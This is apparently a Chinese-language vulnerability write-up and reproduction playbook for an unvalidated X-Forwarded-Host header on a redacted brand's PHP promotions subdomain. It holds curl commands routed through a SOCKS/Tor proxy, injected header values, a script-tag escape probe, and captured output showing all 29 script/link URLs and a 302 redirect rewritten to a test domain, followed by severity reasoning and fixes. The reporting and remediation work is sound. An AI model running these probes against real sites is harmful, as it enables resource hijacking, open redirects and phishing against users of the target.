# promotions 子域 PHP 栈 X-Forwarded-Host 未校验：29 处 script/link 资源 URL 与 302 Location 被整体改写为验证者域

## 一、本质一句话

服务端把**客户端可控且完全不校验的 `X-Forwarded-Host`（XFH）**当作自身主机名，用于生成页面**全部 29 处静态资源绝对 URL**（`<script src>` / `<link href>`）与 `/Promotion/` 的 **302 `Location`**。基线 29 处指向原域，注入后 29 处 100% 变为验证者域，无一条保留原域 —— 这是可控的整页资源引用劫持 + 开放跳转面，而不是普通的「头部反射」。

## 二、适用条件 / 前置

1. 目标是**独立 PHP 栈的落地页子域**（本例 `promotions.<brand>.com`），不要与主站 Next.js 栈的同类缺陷混为一谈 —— 两者注入点与危害面完全不同（见第七节区分表）。
2. 边缘为 Akamai `PWS/8.3.1.0.8` 或同族 CDN；真 `Host` 头走 vhost 白名单，改 Host 会被拒。
3. **零账号、零 Cookie、零凭据**，全部只读 GET。
4. 出口地理敏感：非目标地区出口会被 CDN 地理分流到别的品牌域（实测落到 `301 → www.<other-brand>.uk` 或 10464B 受限页），那是**信道伪影不是目标响应**。必须 `curl -sk --socks5-hostname`（出口侧 DNS）+ `--http1.1`，串行 ≥3.4s，每条请求带唯一 `cb=` 破缓存。
5. **危害成立还需要一个原样透传 XFH 的中间层**（企业代理、共享网关、第三方反代、链接预览/截图 bot）。浏览器无法自发设置该头 —— 报告里必须写明，不能表述成「点链接必中」。
6. 验证一律用 `.example` 保留域，绝不指向真实第三方。

## 三、步骤 0：基线（唯一变量的对照，必做）

```bash
H='https://promotions.<brand>.com'
P='/landing/winners/index.php?lang=th&year=2018&promo=worldcuprussia2018'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PX='--socks5-hostname 127.0.0.1:9050'   # 换成你这条能到达应用层的信道；直连可用 --noproxy '*'

curl -sk $PX --http1.1 -A "$UA" -D base.hdr "$H$P&cb=qa1" -o php_base.html
grep -c '//promotions\.<brand>\.com' php_base.html    # 期望 29
```

基线回显（关键三项）：

```text
HTTP/1.1 200 OK
Server: PWS/8.3.1.0.8
Content-Length: 32846
# grep 结果：29 处 //promotions.<brand>.com；无任何第三方域
```

> 必须确认是 `PWS/8.3.1.0.8` 自答（200 + 大 body），不是 Byte 家族的软 404 页。

## 四、步骤 1：XFH 改写全部资源 URL（决定性判据 1）

```bash
curl -sk $PX --http1.1 -A "$UA" -H 'X-Forwarded-Host: qa241host.example' \
     -D inj.hdr "$H$P&cb=qa2" -o poison1.html

grep -c '//promotions\.qa241host\.example' poison1.html   # 期望 29
grep -c '//promotions\.<brand>\.com'       poison1.html   # 期望 0
```

注入后回显（节选，`Content-Length: 32962`）：

```html
<link rel="stylesheet" type="text/css" href="//promotions.qa241host.example/common/vendor/aos-v2.3.1/css/aos.css" />
<script src="//promotions.qa241host.example/common/vendor/jquery-v3.4.1/jQuery.v3.4.1.js"></script>
<script src="//promotions.qa241host.example/common/js/config.js"></script>
```

覆盖面：jquery / bootstrap / popper / mCustomScrollbar / aos / time-to / owl.carousel / cookies.js / get_client_ip.js / get_referrer.js / click_update_url.js / config.js 全套 **29 条，无一条保留原域**。

**语义细节（判实现方式，别写错）**：

| 输入 XFH | 输出资源域 |
|---|---|
| `qa241host.example` | `//promotions.qa241host.example`（前缀 `promotions.` 恒加） |
| `m.qa241h2.example` | `//promotions.qa241h2.example`（`m.` 被剥离） |
| `qa241nodot`（无点） | `//promotions.` + 空域 |

⇒ 服务端是「取品牌标签 + 拼 XFH」，XFH 段逐字采用。

## 五、步骤 2：302 Location 完全可控（决定性判据 2）

```bash
# 基线
curl -sk $PX --http1.1 -A "$UA" -D - -o /dev/null "$H/Promotion/"
# 注入
curl -sk $PX --http1.1 -A "$UA" -H 'X-Forwarded-Host: qa241redir.example' \
     -D - -o /dev/null "$H/Promotion/?cb=qa3"
```

```text
基线 ：HTTP/1.1 302 Found / Content-Length: 0 / Location: https://www.<brand>.com/en/promotion
注入 ：HTTP/1.1 302 Found / Content-Length: 0 / Location: https://www.qa241redir.example/en/promotion
       Server: PWS/8.3.1.0.8
```

三次独立复现（不同 XFH 值、不同 cb）：`qa241redir.example` ×3、`qa241host.example` ×1，Location 域段全部等于注入值，`www.` 前缀与 `/en/promotion` 路径固定。

## 六、步骤 3：证明这是 XFH 特有缺陷（真 Host 被拦）

```bash
curl -sk $PX --http1.1 -A "$UA" -H 'Host: qa241host.example' -D - -o /dev/null \
     "$H$P&cb=qa4"
```

两次独立重试的回显：

```text
#1 → 000 / 0B / 0.55s（连接被 reset）
#2 → HTTP/1.1 403 Forbidden / Content-Length: 22
     Server: Byte-nginx / Byte-Error-Code: 00060
     x-exception-info: deny code 60 / via: cache02.oversea-US-IAD1
```

⇒ 真 Host 走 CDN vhost 白名单被拒（`deny code 60`），**只有 XFH 这条取值路径直达源站且零校验**。这一条是排除「通用 Host 注入」的关键，报告里必须带上。

## 七、边界与阴性（照抄，勿夸大）

**缓存投毒阴性（决定不升 high）**：同一 URL（带唯一 cb）先以 XFH 毒化（200/32962B、29 处注入域），随后完全匿名、不带任何注入头重读 → 200/32846B、注入域命中 0、原域 29 ⇒ PWS/Byte 未落共享缓存。

**转义/逃逸面阴性**：`X-Forwarded-Host: qa241host.example"><script>alert(1)</script>` → 边缘 `400 / 150B` nginx 默认页。尖括号被拦，只能做**整段 host 可控的资源引用劫持**，不能直接做 HTML 上下文逃逸。

**与主站同类条目的严格区分（不得合并）**：

| 维度 | 本条（promotions 子域） | 主站 Next.js 同类条目 |
|---|---|---|
| 技术栈 | 独立 **PHP** 落地页（`/landing/winners/index.php`、`/Promotion/`） | Next.js App Router SSR |
| 注入点 | **29 处可执行 `script`/`link` 资源 URL + 302 `Location`** | canonical / og:url / JSON-LD / `12bet_*` Cookie Domain |
| 危害落点 | 同源下加载执行验证者域 JS；`/Promotion/` 变钓鱼首跳 | 搜索引擎收录/分享卡片污染、Cookie Domain 污染 |
| 触发原语 | XFH 任意值即改写资源域 | `m.` 前缀才触发 307，其余仅反射 |

## 八、判据表

| 观测 | 结论 |
|---|---|
| 带/不带 XFH 两次请求 `//promotions.<host>` 计数都=29，但域不同 | 资源 URL 取值来自该头（成立） |
| 带/不带 XFH 计数本身不同 | 资源引用不取该头（本条不成立） |
| `/Promotion/` 在 XFH 下 Location 域段 = 注入域 | 开放跳转成立 |
| 注入后 Location 仍为原域 | 跳转目标不可控 |
| 匿名重读毒化 URL 仍见注入域 | 缓存投毒成立，应升级 |
| 真 Host 也能 200 并同样改写 | 非 XFH 特有缺陷（实测为 000 / 403 deny code 60，故排除） |
| 尖括号可闭合标签 | 升级 output encoding validation（实测 400 被拦，阴性） |

## 九、定级与影响（口径固定）

- **medium**：缺陷本体可确定性复现（29/29 全替换、302 Location 三次复现），且危害不言而喻 —— 任一原样透传该头的中间层充当传输者时，受害者浏览器会在**受信源**下加载并执行验证者域 JS（该源可读取 `domain=.<brand>.com`、非 HttpOnly 的分析 Cookie），同时 `/Promotion/` 成为指向验证者域的开放跳转（钓鱼首跳）。
- **未升 high**：浏览器无法自发设置 XFH，触发依赖透传中间层；且本轮未取得从 JS 到会话接管的闭环（会话主 Cookies 为 HttpOnly）。
- 同类目标复用时的通用结论：**「29/29 全替换 + Location 域段全可控」即可定性为 medium**；若同时证明缓存投毒或可直接读会话 Cookie，则升 high。

## 十、失败时的常见原因

- **全站 301 → 另一个品牌域 / 10464B 受限页**：出口地区被 CDN 地理分流，或直连出口受限 —— 换出口/换信道，别当成目标不可达。
- **`grep` 计数两边相同且域也相同**：命中了 CDN 缓存副本 → 每条请求加唯一 `cb=`。
- **只看到 200 反射、看不到改写**：XFH 没被透传（中间代理剥离了该头），换成裸 TCP / 原样透传的代理。
- **改 Host 就连接重置或 403 deny code**：这是**预期行为**（vhost 白名单），不是失败；改 Host 从来不是本条的利用路径。
- **带 `<` `>` 的 XFH 得 400**：边缘 WAF 拦截，属阴性，不要反复重试。

## 十一、修复建议

- 资源 URL 与跳转目标一律取自**配置里的固定站点根**，不要用 `X-Forwarded-Host` 生成任何 URL。
- 若必须支持多域，用**显式白名单映射**（`X-Forwarded-Host` → 站点根），未命中即回落默认根。
- 静态资源改用相对路径（去掉 `//host` 前缀），从根上消除该攻击面。